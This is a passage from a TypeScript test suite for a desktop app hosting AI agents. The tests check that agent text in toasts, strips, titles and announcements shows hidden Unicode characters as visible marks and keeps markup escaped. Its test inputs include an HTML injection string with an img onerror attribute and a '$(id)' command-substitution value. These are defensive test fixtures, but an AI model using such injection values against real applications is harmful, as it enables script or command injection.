    const note = { id: 'n1', title: 'T', text: RAWT };
    (win as unknown as { open(a: unknown, n: unknown, an: unknown, x: number, y: number, o: boolean): void }).open({ id: 'a' }, note, null, 1, 1, true);
    handlers.click({ target: { closest: () => ({ dataset: { nmact: 'copy' } }) } });
    same(copied, RAWT, 'RAW-NOTE: the Notes drawer Copy puts the note text on the clipboard byte-equal');
    ok(String((win as unknown as { deskText(t: string): string }).deskText(note.text)).includes('⟦U+202E⟧'), 'RAW-NOTE: the same note still shows its marks on the screen');
  }
  // (c) the tool chip's Copy: main's real store (after main's own outward step, with a held value in the argument so that Copy asks) and the window's copyChipArg handler
  {
    const writes: string[] = [];
    const HELD_V = 'held-' + rnd(12);
    const store = createToolArgCopies({ write: (t) => { writes.push(t); } });
    const e = { type: 'toolCall', sessionId: 's1', callId: 'c1', tool: 'bash', phase: 'start', timestamp: 1, args: { command: RAWT + ' ' + HELD_V } } as unknown as Parameters<typeof outward>[0];
    const out = store.see(e as never, outward(e, [HELD_V]) as never);
    const page = [one('const marksClosed='), one('const MDP='), one('const OUT_SHOWN='), one('const SHORT='), upto('function chipArg(', (l) => l === '}'), one('const CHIP_COPY_FAIL='), upto('async function copyChipArg(', (l) => l === '}')].join('\n');
    const win = vm.createContext({ window: { DurbarMdPlain: MP }, esc: (x: string) => String(x), toast: () => ({ classList: { add: () => undefined } }), copiedLabel: () => undefined,
      askDialog: async () => ({ value: 'copy' }), bridge: { copyToolArg: async (sid: string, cid: string, ok: boolean) => store.copy(sid, cid, ok) } });
    vm.runInContext(page + '\nthis.go=copyChipArg;this.chipArg=chipArg;', win);
    const b = { isConnected: true };
    const done = (win as unknown as { go(b: unknown, cp: unknown): Promise<void> }).go(b, { sid: 's1', callId: 'c1', ask: (out as { argsMasked?: boolean }).argsMasked === true, rec: null });
    pending.push(done.then(() => { same(writes[writes.length - 1], RAWT + ' ' + HELD_V, 'RAW-CHIP: the tool chip Copy writes the argument byte-equal'); }));
    const c = (win as unknown as { chipArg(t: string, r: string): { full: string; label: string } }).chipArg('bash', RAWT);
    ok(c.full.includes('⟦U+202E⟧'), 'RAW-CHIP: the same chip still shows the marks on the screen');
  }
}

// 12. spec 120 stage 2 slice 2a-2, part 1 (FR-441): the chat's notes, announcements, toasts and notice strips, the Auto-follow notice, runtime and session titles,
//     the chat's labels of a session's name and MCP restart names show agent text as sent, each hidden character as its mark. Each surface runs its own code,
//     cut out of app.js, in jsdom; each site has its own assert (a mutant that drops the reading at one site fails there). Kept from test-announce-mask.ts and
//     test-live-mask.ts (removed with the masks): the 300 cut, priority, blank lines, the parts, every toast and strip through one point.
{
  const { JSDOM } = require('jsdom') as { JSDOM: new (html: string) => { window: Window & typeof globalThis } };
  const SHOWN = (t: string): string => (MP as unknown as { shown(t: string): string }).shown(t);
  const MARK = (t: string): string => (MP as unknown as { markHidden(t: string): string }).markHidden(t);
  const escH = (s: string): string => s.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c] as string));
  const at = (sub: string): number => { const i = APP.findIndex((l) => l.includes(sub)); assert.ok(i >= 0, sub); assert.strictEqual(APP.filter((l) => l.includes(sub)).length, 1, `app.js has one line with ${sub}`); return i; };
  const block = (head: string): string => upto(head, (l) => l === '}');
  const CMD = 'run echo \\\\$(id) \\_build';
  /* text built as HTML (a toast's or a strip's markup): the HTML parser itself drops a NUL in text (and turns one in an attribute into U+FFFD), so it never
     reaches the screen raw and has no mark there; every other hidden character must show its mark */
  const HIDH = HID.filter((c) => c !== '\x00'), CCH = 'p' + HIDH.join('q') + 'r';
  const marksH = (out: unknown, what: string): void => { const o = String(out);
    eq(HID.filter((c) => o.includes(c)).map((c) => 'U+' + c.codePointAt(0)!.toString(16)), [], `MARKS ${what}: no raw hidden character stays`);
    eq(HIDH.map((c) => '\u27e6U+' + c.codePointAt(0)!.toString(16).toUpperCase().padStart(4, '0') + '\u27e7').filter((m) => !o.includes(m)), [], `MARKS ${what}: every hidden character shows as its mark`); };
  // (a) announcements: announce, annLine, liveText
  {
    const el: { textContent: string | null } = { textContent: null };
    let timer: (() => void) | null = null;
    const ctx = vm.createContext({ window: { DurbarMdPlain: MP }, DurbarCutText: CT, $: (id: string) => (id === 'srAnnounce' ? el : null), Date,
      setTimeout: (f: () => void) => { timer = f; return 1; }, clearTimeout: () => { timer = null; }, document: new JSDOM('<!doctype html><body></body>').window.document });
    vm.runInContext([one('const marksClosed='), one('const MDP='), one('const deskText='), one('let announceT='), one('const ANN_REQUEST='), one('function liveText('), one('function annCut('), one('function annLine('), one('function announce('),
      one('function joinQuestionParts('), one('function requestRaw(')].join('\n') + '\nthis.announce=announce;this.requestRaw=requestRaw;', ctx);
    const C = ctx as unknown as { announce(t: unknown, p?: number): void; requestRaw(n: unknown): string };
    const fire = (): string | null => { if (timer) (timer as () => void)(); timer = null; return el.textContent; };
    const say = (t: unknown, p?: number): string | null => { el.textContent = null; timer = null; C.announce(t, p); return fire(); };
    for (const v of ALL) {
      eq(say(v + ' finished. New reply.'), v + ' finished. New reply.', 'ANN a line is said as sent: ' + v.slice(0, 4));
      eq(say([v, ' needs your OK: ', 'cat ' + v]), v + ' needs your OK: cat ' + v, 'ANN-PARTS the parts are said as sent: ' + v.slice(0, 4));
    }
    marksOk(say('Ada ' + CC), 'ANN a line');
    marksOk(say(['n' + CC, ' asks: ', 'q' + CC], 1), 'ANN-PARTS every part');
    eq(say({ text: 'm' + CC, max: 400 }), MARK('m' + CC), 'ANN-MAX a {text,max} part is marked');
    eq(say(['Ada', ' needs your OK: ', CMD]), 'Ada needs your OK: ' + CMD, 'ANN a command is said with its escapes, as it runs');
    const long = String(say('x'.repeat(290) + ' ' + V.tok));
    eq(long, CT.cutText('x'.repeat(290) + ' ' + V.tok, 300), 'ANN the line is cut at 300 (by code point, with …)');
    /* review of #2367, R3: the cuts never split a surrogate pair or a visible mark */
    const lone = (t: unknown): boolean => /[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/.test(String(t));
    { const e = say('x'.repeat(298) + '\u{1F600}' + 'yy'); ok(!lone(e) && e === 'x'.repeat(298) + '\u{1F600}' + '…', 'ANN-CUT an emoji at the 300 cut is never split: ' + JSON.stringify(String(e).slice(-4))); }
    { const e = say('x'.repeat(296) + '\u27e6cut\u27e7yy'); eq(e, 'x'.repeat(296) + '…', 'ANN-CUT-LOOK a \u27e6cut\u27e7 marker at the 300 cut goes whole'); }
    { const e = say('x'.repeat(290) + '\u27e6and 3 more lookalike letters\u27e7yy'); eq(e, 'x'.repeat(290) + '…', 'ANN-CUT-LOOK the "and N more lookalike letters" marker at the 300 cut goes whole'); }
    { const e = say('x'.repeat(295) + '\u0430\u27e6U+0430 Cyrillic\u27e7yyyy'); eq(e, 'x'.repeat(295) + '\u0430…', 'ANN-CUT-LOOK a lookalike marker at the 300 cut goes whole (review of PR 2370, Ruben\'s side 2)'); }
    { const e = say('x'.repeat(295) + '\u{E0041}' + 'yyyy'); eq(e, 'x'.repeat(295) + '…', 'ANN-CUT a 5-digit mark (a tag character) at the 300 cut goes whole'); }
    { const e = say('x'.repeat(295) + '\u202e' + 'yyyy'); eq(e, 'x'.repeat(295) + '…', 'ANN-CUT a mark at the 300 cut goes whole, never half of it'); }
    { const e = say({ text: 'y'.repeat(158) + '\u{1F600}' + 'zz', max: 160 }); ok(!lone(e) && e === 'y'.repeat(158) + '\u{1F600}' + '…', 'ANN-MAX-CUT an emoji at a part\'s cut is never split: ' + JSON.stringify(String(e).slice(-4))); }
    { const e = say({ text: 'y'.repeat(155) + '\u202ezzzz', max: 160 }); eq(e, 'y'.repeat(155) + '…', 'ANN-MAX-CUT a mark at a part\'s cut goes whole'); }
    { const e = say({ text: '\u27e6' + 'y'.repeat(200), max: 160 }); eq(e, '\u27e6' + 'y'.repeat(158) + '…', 'ANN-CUT-LIT an agent\'s own \u27e6 is ordinary text: the cut keeps the text (review of PR 2370, 2)'); }
    const mcp = String(say(['Ada', ': ', 'an MCP server asks for input. ', { text: 'y'.repeat(150) + ' ' + V.tok, max: 160 }]));
    eq(mcp, 'Ada: an MCP server asks for input. ' + CT.cutText('y'.repeat(150) + ' ' + V.tok, 160), 'ANN-MAX the MCP message is cut at its max');
    eq(say('   '), null, 'ANN a blank line is not said');
    el.textContent = null; C.announce('Ada finished.'); C.announce('   '); eq(fire(), 'Ada finished.', 'ANN a blank line does not push a waiting line aside');
    el.textContent = null; C.announce('Ada needs your OK: run tests', 1); C.announce('Showing all agents.'); eq(fire(), 'Ada needs your OK: run tests', 'ANN a request outranks a status (spec 005 FR-237)');
    const card = new JSDOM('<!doctype html><div class="note perm"><b>Needs your OK:</b> <span class="psum"></span><span class="pstate"></span></div>').window.document.querySelector('.note') as Element;
    (card.querySelector('.psum') as Element).textContent = CMD + ' ' + V.tok;
    eq(say(['Ada', ' needs your OK: ', C.requestRaw(card)], 1), 'Ada needs your OK: ' + CMD + ' ' + V.tok, 'ANN the queue line says the card\'s own words (requestRaw)');
  }
  // (b) toasts, the four notice strips and the Auto-follow status line, each built by its own function
  const STRIP: { away: unknown; follow: string } = { away: null, follow: '' };
  const dom = new JSDOM('<!doctype html><body><div id="toasts"></div>' + ['mcpStrip', 'restoreStrip', 'crashStrip', 'awayStrip', 'followStrip'].map((i) => `<div id="${i}" hidden></div>`).join('')
    + '<h2 id="panelTitle"></h2><h2 id="plainTitle"></h2><p id="scToHint"></p></body>');
  const doc = dom.window.document;
  const notes: Element[] = [], said: string[] = [], mem: string[] = [], states: string[] = [];
  const chat = { el: doc.createElement('div') };
  const ctx = vm.createContext({ window: { DurbarMdPlain: MP, DurbarSessionName: require(path.join(R, 'sessionname.js')), DurbarScreens: { openSettings() {} } }, DurbarCutText: CT, document: doc,
    $: (id: string) => doc.getElementById(id), setTimeout: () => 1, clearTimeout: () => undefined, placeToasts() {}, holdTimer() {}, scheduleRender() {}, focusIn() {}, ResizeObserver: undefined,
    mcpL: { closed: false, open: false, items: new Map() }, liveById: (id: string) => ({ id, info: { resumeLast: true } }), agents: [] as unknown[], roomOf: (a: { room: unknown }) => a.room, ui: {},
    updatePanelHeader() {}, busy: () => () => undefined, bridge: { sinceAway: async () => STRIP.away, runScheduleNow: async () => ({ ok: true }), sandboxContinue: async () => ({ ok: true }) }, demoOn: false, SSUM: null,
    AF_ON: true, AF_PAUSED: false, AF_HOLD: '', afLive: () => [], afPanelId: () => null, byId: (id: string) => ({ id, name: STRIP.follow }), afCanOpen: () => true, afGo() {}, afSetPaused() {},
    AF: { position: () => ({ index: -1, count: 0 }), positionText: () => 'none', statusText: (o: { name?: string }) => 'Following ' + (o.name || '') + '.' }, AFT: { ids: () => ['f1'], pendingList: () => [], size: 1 },
    titleRenameable: (a: { ren?: boolean }) => a.ren !== false, ICON: () => '', canRenameSession: () => false, liveRoot: (a: unknown) => a, answerObs: null, renderSchedDlg() {},
    addNote: (c: unknown, html: string) => { const n = doc.createElement('div'); n.className = 'note'; n.innerHTML = html; notes.push(n); return n; }, noteSeen: (n: unknown, t: string) => { said.push(t); },
    announce: (t: string) => { said.push(t); }, refreshMemNote: (a: unknown, t: string) => { mem.push(t); }, mcpNotSent() {}, closeTurn() {}, modeRefusalAction() {}, apRepaint() {},
    setState: (a: unknown, s: string, l: unknown, t: string) => { states.push(t); }, liveChat: () => chat, changeModeButton() {}, afOnAccepted() {} });
  vm.runInContext([one('const marksClosed='), one('const MDP='), one('const deskText='), one('const plainExcerpt='), one('const SHORT='), one('const esc='), one('const SN='), one('function liveText('), one('function annCut('), one('function annLine('), one('function liveMarks('),
    one('function toast('), upto('function mountToast(', (l) => l.endsWith('}')), block('function toastActions('), block('function paintMcpStrip('), block('function renderRestoreStrip('), one('const crashSt='), one('const crashLeft='),
    block('function paintCrashStrip('), upto('const awayWords=', (l) => l.endsWith('};')), block('async function renderAwayStrip('), block('function afRender('),
    one('const nameShown='), one('const menuLabel='), one('const typingIndicator='), one('const panelTipOf='), one('const panelTitleHTML='), block('function paintPanelTitle('),
    block('function applyTitle('), block('function repaintName('), one('const PIN_SVG='), block('function prevRow('), one('const MCPRE_NAME='), block('function openLinkExternal('), block('function showSandboxNotice(')].join('\n')
    + '\nthis.P={toast,toastActions,paintMcpStrip,renderRestoreStrip,paintCrashStrip,renderAwayStrip,afRender,crashSt,nameShown,menuLabel,typingIndicator,panelTipOf,panelTitleHTML,paintPanelTitle,applyTitle,prevRow,MCPRE_NAME,openLinkExternal,showSandboxNotice};', ctx);
  type Fn = (...a: unknown[]) => unknown;
  const P = (ctx as unknown as { P: Record<string, Fn> }).P;
  const CS = (ctx as unknown as { P: { crashSt: { items: unknown[]; pick: boolean; missing: number } } }).P.crashSt;
  const C2 = ctx as unknown as { agents: unknown[]; mcpL: { closed: boolean; open: boolean; items: Map<string, unknown> }; bridge: Record<string, unknown> };
  const all = (el: Element): string => [el.textContent || '', ...[el, ...Array.from(el.querySelectorAll('*'))].flatMap((e) => ['title', 'aria-label'].map((k) => e.getAttribute(k) || ''))].join('\n');
  // toasts
  for (const v of ALL) {
    const t = P.toast('Theme <b>' + escH(v) + '</b> removed. <span title="' + escH(v) + '" aria-label="' + escH(v) + '">x</span>') as Element;
    eq(t.textContent, 'Theme ' + v + ' removed. x', 'TOAST a toast shows the value as sent: ' + v.slice(0, 4));
    eq([t.querySelector('span')!.getAttribute('title'), t.querySelector('span')!.getAttribute('aria-label')], [v, v], 'TOAST a toast\'s labels as sent: ' + v.slice(0, 4));
  }
  { const t = P.toast('Theme <b>' + escH('n' + CCH) + '</b> <i title="' + escH('t' + CCH) + '" aria-label="' + escH('l' + CCH) + '">x</i>') as Element;
    marksH(t.textContent, 'TOAST text'); marksH(t.querySelector('i')!.getAttribute('title'), 'TOAST title'); marksH(t.querySelector('i')!.getAttribute('aria-label'), 'TOAST aria-label');
    eq((P.toast('a\x00b') as Element).textContent, 'ab', 'TOAST a NUL in a toast\'s markup is dropped by the HTML parser (never shown raw)');
    const b = 'Theme <b>Night shift</b> removed. Run <code>git log \\*.md</code> again, echo \\\\$(id).';
    eq((P.toast(b) as Element).innerHTML, b, 'TOAST a toast with nothing hidden is kept byte for byte, markup and backslashes included'); }
  { const t = P.toastActions(escH('fix ' + CCH) + ' moved.', [{ label: 'Undo', onClick() {} }], 1000) as Element;
    marksH(t.firstElementChild!.textContent, 'TOAST-ACT the message');
    eq(Array.from(t.querySelectorAll('button.toast-act')).map((b) => b.textContent), ['Undo'], 'TOAST-ACT the buttons are kept'); }
  eq(doc.getElementById('toasts')!.children.length > 0, true, 'TOAST the toasts are shown in #toasts');
  // the four strips and the Auto-follow line
  const nm = 'f' + CC + ' ' + V.tok;
  C2.agents = [{ id: 'a1', live: true, info: { permMode: 'allow', permRestored: true }, room: { id: 'r1', name: nm } }];
  P.renderRestoreStrip(); { const r = doc.getElementById('restoreStrip')!; marksOk(r.textContent, 'STRIP-RESTORE'); ok(!r.hidden && r.textContent!.includes(V.tok), 'STRIP-RESTORE shown, the folder as sent'); }
  Object.assign(CS, { items: [{ id: 'c1', folderName: nm, adapterId: 'claude' }], pick: true, missing: 0 }); P.paintCrashStrip();
  { const r = doc.getElementById('crashStrip')!; marksH(all(r), 'STRIP-CRASH'); ok(!r.hidden && r.textContent!.includes(V.tok), 'STRIP-CRASH shown, the folder as sent'); }
  const awayDone = (async () => { STRIP.away = { awayMs: 3600000, missed: [{ id: 's1', folderName: nm, prompt: 'p ' + CC }] }; await P.renderAwayStrip();
    const r = doc.getElementById('awayStrip')!; marksH(all(r), 'STRIP-AWAY'); ok(!r.hidden && r.textContent!.includes(V.tok), 'STRIP-AWAY shown, the folder as sent'); })();
  pending.push(awayDone);
  for (const open of [false, true]) { C2.mcpL.items = new Map([['k1', { key: 'k1', name: 's' + CC + ' ' + V.tok, where: '/w/' + CC, reason: 'it said ' + V.url + CC, fix: 'Sign in again', kind: 'file' }]]); C2.mcpL.open = open; C2.mcpL.closed = false; P.paintMcpStrip();
    const r = doc.getElementById('mcpStrip')!; marksH(all(r), `STRIP-MCP (${open ? 'list' : 'one line'})`); ok(!r.hidden && (!open || r.textContent!.includes(V.url)), `STRIP-MCP (${open ? 'list' : 'one line'}) shown, as sent`); }
  STRIP.follow = nm; P.afRender(); { const t = doc.getElementById('afText')!.textContent; eq(t, 'Following ' + MARK(nm) + '.', 'FOLLOW the Auto-follow line names the agent as sent, marks shown'); }
  // the chat's labels of a session's name (FR-197)
  for (const v of ALL) eq(P.nameShown({ name: v }), v, 'NAME nameShown as sent: ' + v.slice(0, 4));
  const a = { id: 's1', name: 'n' + CC, alias: 'n' + CC, ren: true };
  marksOk(P.nameShown(a), 'NAME nameShown'); marksOk(P.panelTipOf(a), 'NAME panelTipOf'); marksOk(P.menuLabel('Profile for ', a), 'NAME menuLabel');
  marksOk((P.typingIndicator(a) as Element).getAttribute('aria-label'), 'NAME typingIndicator');
  { const h = new JSDOM('<!doctype html><div>' + String(P.panelTitleHTML(a)) + '</div>').window.document.body; marksOk(all(h), 'NAME panelTitleHTML'); }
  { const h = doc.getElementById('panelTitle')!; h.innerHTML = '<button class="ttl-btn"></button>'; P.paintPanelTitle(a, h); marksOk(all(h), 'NAME paintPanelTitle (renameable)');
    const h2 = doc.getElementById('plainTitle')!; P.paintPanelTitle({ ...a, ren: false }, h2); marksOk(all(h2), 'NAME paintPanelTitle (plain)'); }
  { const hint = APP.filter((l) => l.includes("$('scToHint').textContent=")); eq(hint.length, 1, 'NAME one line repaints the schedule hint');
    vm.runInContext('this.paintHint=tgt=>{' + hint[0] + '};', ctx); (ctx as unknown as { paintHint(t: unknown): void }).paintHint(a); marksOk(all(doc.getElementById('scToHint')!), 'NAME the schedule hint'); }
  // titles: a runtime title (applyTitle, read once where it arrives) and a previous session's title (prevRow)
  for (const v of ALL) {
    const ag = { id: 'x', alias: '', folderLabel: 'web', title: '' } as Record<string, string>;
    P.applyTitle(ag, 'Fix ' + v); eq([ag.title, ag.name], ['Fix ' + v, 'Fix ' + v], 'TITLE a runtime title is the name as sent: ' + v.slice(0, 4));
    const row = new JSDOM('<!doctype html>' + String(P.prevRow({}, 'cli', 'k', 'Fix ' + v, '', '', {}, null))).window.document;
    eq(row.querySelector('.prev-t')!.textContent, 'Fix ' + v, 'PREV a previous session\'s title as sent: ' + v.slice(0, 4));
  }
  { const ag = { id: 'x', alias: '', folderLabel: 'web', title: '' } as Record<string, string>; P.applyTitle(ag, 'Fix \\_a ' + CC); eq(ag.title, SHOWN('Fix \\_a ' + CC), 'TITLE a runtime title: escapes undone, marks (deskText)'); marksOk(ag.name, 'TITLE the name');
    const row = new JSDOM('<!doctype html>' + String(P.prevRow({}, 'cli', 'k', 'Fix \\_a ' + CC, '', '', {}, null))).window.document;
    eq(row.querySelector('.prev-t')!.textContent, SHOWN('Fix \\_a ' + CC), 'PREV a previous session\'s title: escapes undone, marks (deskText)'); marksOk(row.querySelector('.prev-t b, b')!.getAttribute('title'), 'PREV the title\'s tooltip');
    eq(new JSDOM('<!doctype html>' + String(P.prevRow({}, 'cli', 'k', '', '', '', {}, null))).window.document.querySelector('.prev-t')!.textContent, 'Session', 'PREV an empty title reads Session'); }
  { const L = APP[at('LIVE.agents.push({id:info.id,name:SN().displayName(')];
    ok((L.match(/deskText\(info\.title\)\|\|undefined/g) || []).length === 2 && !/safeMask|liveText\(info/.test(L), 'TITLE-START a session\'s starting title (addLiveAgent) is read through deskText, for its name and its title'); }
  // MCP restart names
  eq(P.MCPRE_NAME('srv ' + V.tok), 'srv ' + V.tok, 'MCPRE an MCP restart name as sent'); eq(P.MCPRE_NAME('s\\_a\u202eb\u200bc'), 's_a\u27e6U+202E\u27e7b\u27e6U+200B\u27e7c', 'MCPRE escapes undone, marks (deskText)');
  eq(P.MCPRE_NAME('x'.repeat(80)), CT.cutText('x'.repeat(80), 64), 'MCPRE cut at 64');
  // the open-link toast (no bridge.openExternal: the simulator's words)
  /* review of #2367 (Ruben's side, 5): every changed note and toast gets markup in its agent text: shown as text, no element made (esc kept) */
  const MK = '<img src=x class=evil onerror="1"><b class=evil>b</b>';
  const noMarkup = (el: Element, what: string): void => ok(!el.querySelector('img, .evil'), `ESC ${what}: the agent's markup is shown as text, no element is made`);
  { delete C2.bridge.openExternal; const before = doc.getElementById('toasts')!.children.length; P.openLinkExternal('https://example.test/?k=' + V.tok.slice(4) + '\\_' + MK + CC);
    const t = doc.getElementById('toasts')!.lastElementChild!; ok(doc.getElementById('toasts')!.children.length === before + 1, 'LINK the open-link toast is shown');
    eq(t.querySelector('code')!.textContent, CT.cutText(SHOWN('https://example.test/?k=' + V.tok.slice(4) + '\\_' + MK + CC), 80), 'LINK the open-link toast shows the address as sent (deskText), cut at 80'); noMarkup(t, 'LINK'); }
  // the sandbox notice and its announcement
  { notes.length = 0; said.length = 0; const err = 'Sandbox \\_x ' + MK + V.home + ' ' + CC;
    P.showSandboxNotice({ id: 's1' }, { text: err, actions: [] }); eq(notes[0].textContent, SHOWN(err), 'SBX the sandbox notice shows main\'s text (deskText)'); eq(said[said.length - 1], SHOWN(err), 'SBX its announcement (deskText)'); noMarkup(notes[0], 'SBX'); }
  // the send, refusal and slash lines, the Could not continue toast, the Autopilot and reviewer errors: each line of app.js run with a fake reply
  const run = (first: string, n: number, args: string, call: unknown[]): void => { const i = at(first); vm.runInContext('this.go=(' + args + ')=>{' + APP.slice(i, i + n).join('\n') + '\n};', ctx); (ctx as unknown as { go: Fn }).go(...call); };
  const err = 'boom \\_x ' + MK + V.key + ' ' + CC;
  for (const why of ['rulesChanged', 'tooLong', 'inFlight']) {
    notes.length = 0; said.length = 0; mem.length = 0; run("if(r&&(r.refused==='rulesChanged'", 1, 'a,chat,r,text,fromComposer,atts', [{}, chat, { ok: false, refused: why, error: err }, 'hi', true, []]);
    eq([notes[0].textContent, said[0], mem[0]], [SHOWN(err), SHOWN(err), SHOWN(err)], `REFUSED the ${why} note, its announcement and the memory line show main's words (deskText)`); noMarkup(notes[0], 'REFUSED ' + why);
  }
  notes.length = 0; said.length = 0; states.length = 0; run("if(!r.ok){closeTurn(a);const n=addNote(chat,'Send failed: '", 3, 'a,chat,r', [{}, chat, { ok: false, error: err }]);
  eq([notes[0].textContent, said[0]], ['Send failed: ' + SHOWN(err), 'Send failed: ' + SHOWN(err)], 'SENDFAIL the Send failed note and its announcement show the app\'s error (deskText)'); noMarkup(notes[0], 'SENDFAIL');
  notes.length = 0; run("if(!r.ok){closeTurn(a);const n=addNote(chat,'Send failed: '", 3, 'a,chat,r', [{}, chat, { ok: true, slash: '/x\\_' + MK + CC, slashNote: 'n\\_' + MK + CC }]);
  eq(notes[0].textContent, 'Sent the text of ' + CT.cutText(SHOWN('/x\\_' + MK + CC), 160) + ' (the agent app does not load it in Durbar’s sessions). ' + CT.cutText(SHOWN('n\\_' + MK + CC), 200), 'SLASH the Sent the text of note (deskText, both parts)'); noMarkup(notes[0], 'SLASH');
  notes.length = 0; run("if(!r.ok){closeTurn(a);const n=addNote(chat,'Send failed: '", 3, 'a,chat,r', [{}, chat, { ok: true, slashNote: 'n\\_' + MK + CC }]);
  eq(notes[0].textContent, CT.cutText(SHOWN('n\\_' + MK + CC), 240), 'SLASH-NOTE the size-cap note (deskText)'); noMarkup(notes[0], 'SLASH-NOTE');
  { const before = doc.getElementById('toasts')!.children.length; run("toast('Could not continue: '", 1, 'r', [{ ok: false, error: err }]);
    ok(doc.getElementById('toasts')!.children.length === before + 1 && doc.getElementById('toasts')!.lastElementChild!.textContent === 'Could not continue: ' + SHOWN(err), 'CONTINUE the Could not continue toast shows main\'s error (deskText)'); noMarkup(doc.getElementById('toasts')!.lastElementChild!, 'CONTINUE'); }
  notes.length = 0; run("'Autopilot did not start: '", 1, 'a,res', [{}, { ok: false, error: err }]);
  eq(notes[0].textContent, 'Autopilot did not start: ' + SHOWN(err), 'AUTOPILOT the Autopilot did not start note (deskText)'); noMarkup(notes[0], 'AUTOPILOT');
  notes.length = 0; run('if(res&&res.ok)a.info.assisted=', 2, 'a,res', [{ info: {} }, { ok: false, error: err }]);
  eq(notes[0].textContent, SHOWN(err), 'ASSISTED the reviewer switch\'s error note (deskText)'); noMarkup(notes[0], 'ASSISTED');
  // R1 (review of #2367): every other site that names a session through nameShown, run with its own code: an alias holding the hidden characters
  //     (not marked where it is set, unlike a runtime title) must show each mark at each site (the old FR-197 rows of test-live-mask.ts, moved here)
  {
    const runR = (first: string, n: number, args: string, call: unknown[], tail: string, pre = ''): unknown => { const i = at(first);
      vm.runInContext('this.goR=(' + args + ')=>{' + pre + APP.slice(i, i + n).join('\n') + '\n' + tail + '\n};', ctx); return (ctx as unknown as { goR: Fn }).goR(...call); };
    const al = { id: 'sA', name: 'n' + CC, alias: 'n' + CC, folderLabel: 'web', title: '', info: { adapterId: 'claude' }, ren: true };
    Object.assign(ctx, { RETRY_TIP: 'r', coffeeNoRetry: () => '', coffeeWord: () => 'coffee break',
      MODE_NAME: { allow: 'Allow all', ask: 'Ask first' }, needsMeOrder: () => [al], railAge: () => '1 min', railAgeSaid: () => '1 minute', railReq: () => 'req',
      APW: { placeholder: () => 'Goal', attachTip: () => 't' }, kindWord: () => 'Claude Code', capsFor: () => ({}), fitPlaceholder() {} });
    // the coffee-break menu: its label and its Open chat item (openCoffeeMenu's own three lines)
    const m = runR("  const it=(act,label,sub,dis)=>", 3, 'a,can,left', [al, true, ''], 'return m;') as Element;
    marksOk(m.getAttribute('aria-label'), 'NAME-COFFEE the coffee-break menu label');
    marksOk(m.querySelector('[data-cact="open"]')!.textContent, 'NAME-COFFEE-ITEM the coffee-break menu\'s Open chat item');
    // the Real office's header initial (an away agent or no picture)
    { const port = doc.createElement('div'); runR("t.className='rp-ini';t.textContent=Array.from(String(", 1, 'a,port', [{ ...al, name: '‮' + 'x' }, port], '', 'if(false){}\n');
      eq(port.textContent, '⟦', 'NAME-INITIAL the header initial of a name that starts with a direction override is its mark\'s first character, never the raw override'); }
    // the answer bar's name (shown and on a rename)
    { const bar = doc.createElement('div'); bar.innerHTML = '<b class="ab-n"></b>'; runR("const nm=bar.querySelector('.ab-n');nm.textContent=", 1, 'a,bar', [al, bar], '');
      marksOk(bar.querySelector('.ab-n')!.textContent + ' ' + bar.querySelector('.ab-n')!.getAttribute('title'), 'NAME-BAR the answer bar\'s name and its tooltip');
      const bar2 = doc.createElement('div'); bar2.innerHTML = '<b class="ab-n"></b>'; runR('const rename=()=>{const nm=bar.querySelector', 1, 'a,bar', [al, bar2], 'rename();');
      marksOk(bar2.querySelector('.ab-n')!.textContent + ' ' + bar2.querySelector('.ab-n')!.getAttribute('title'), 'NAME-BAR-RENAME the answer bar after a rename'); }
    // the line after a mode switch from Read-only
    { const l = runR("l.textContent='Now in '+MODE_NAME[mode]+'. Ask '+", 1, 'a,mode', [al, 'allow'], 'return l;', "const l=document.createElement('p');\n") as Element;
      marksOk(l.textContent, 'NAME-RO-DONE the line after a mode switch'); }
    // Your door's rows
    { const rows = runR('const list=needsMeOrder(), now=Date.now(), rows=list.map(', 1, '', [], 'return rows;') as Array<{ name: string }>;
      marksOk(rows[0].name, 'NAME-DOOR Your door\'s row'); }
    // repaintName: the header, the chat's label and the composer's label follow a rename
    { doc.body.insertAdjacentHTML('beforeend', '<div id="chat"></div><textarea id="msgInput"></textarea>'); (ctx as unknown as { ui: { selected: string } }).ui.selected = 'sA';
      doc.getElementById('panelTitle')!.innerHTML = '<button class="ttl-btn"></button>';
      vm.runInContext('this.rp=repaintName;', ctx); const sn = { ...al, name: '' }; (ctx as unknown as { rp(a: unknown): void }).rp(sn);
      marksOk(doc.getElementById('chat')!.getAttribute('aria-label'), 'NAME-REPAINT the chat\'s label after a rename (repaintName)');
      marksOk(doc.getElementById('msgInput')!.getAttribute('aria-label'), 'NAME-REPAINT-COMPOSER the composer\'s label after a rename (repaintName)');
      marksOk(all(doc.getElementById('panelTitle')!), 'NAME-REPAINT-HEADER the header after a rename (repaintName)');
      // apComposer: Autopilot off puts the composer's label back with the name
      doc.getElementById('msgInput')!.setAttribute('aria-label', 'x'); vm.runInContext(block('function apComposer(') + '\nthis.apc=apComposer;', ctx);
      (ctx as unknown as { apc(a: unknown): void }).apc({ ...al, info: { adapterId: 'claude', autopilot: false } });
      marksOk(doc.getElementById('msgInput')!.getAttribute('aria-label'), 'NAME-APCOMPOSER the composer\'s label when Autopilot is off (apComposer)');
      (ctx as unknown as { ui: { selected: string } }).ui.selected = ''; }
    // the chat panel's template: the header's label, the chat's label, the composer's placeholder and label read nameShown (each line pinned on its own)
    for (const [what, sub] of [['NAME-TPL-HEADER', '<h2 id="panelTitle" tabindex="-1" title="${esc(panelTipOf(a))}"${titleRenameable(a)?` aria-label="${esc(nameShown(a))}"`'],
      ['NAME-TPL-CHAT', 'aria-label="Chat with ${esc(nameShown(a))}"'], ['NAME-TPL-COMPOSER', 'placeholder="Message ${esc(nameShown(a))}…" aria-label="Message ${esc(nameShown(a))}"']])
      ok(APP.filter((l) => l.includes(sub)).length === 1, `${what} the chat panel template reads nameShown there`);
  }
  // R2 (review of #2367): the question and the MCP form are read out with the card's own words, never the raw text; since part 2 the card's words are as sent,
  //     so a planted token on the card is said too (FR-441); the full cards are run in section 13
  {
    const tok = V.tok, said0 = said.length;
    Object.assign(ctx, { renderInboxBtn() {}, ANN_REQUEST: 1 });
    const card = doc.createElement('div'); card.innerHTML = '<div class="q-md"><p>card words ' + tok + '</p></div>';
    run("announce([a.name,' asks: ',", 1, 'a,qs,n', [{ name: 'Ada' }, [{ question: 'raw words' }], card]);
    const q = JSON.stringify(said[said.length - 1]);
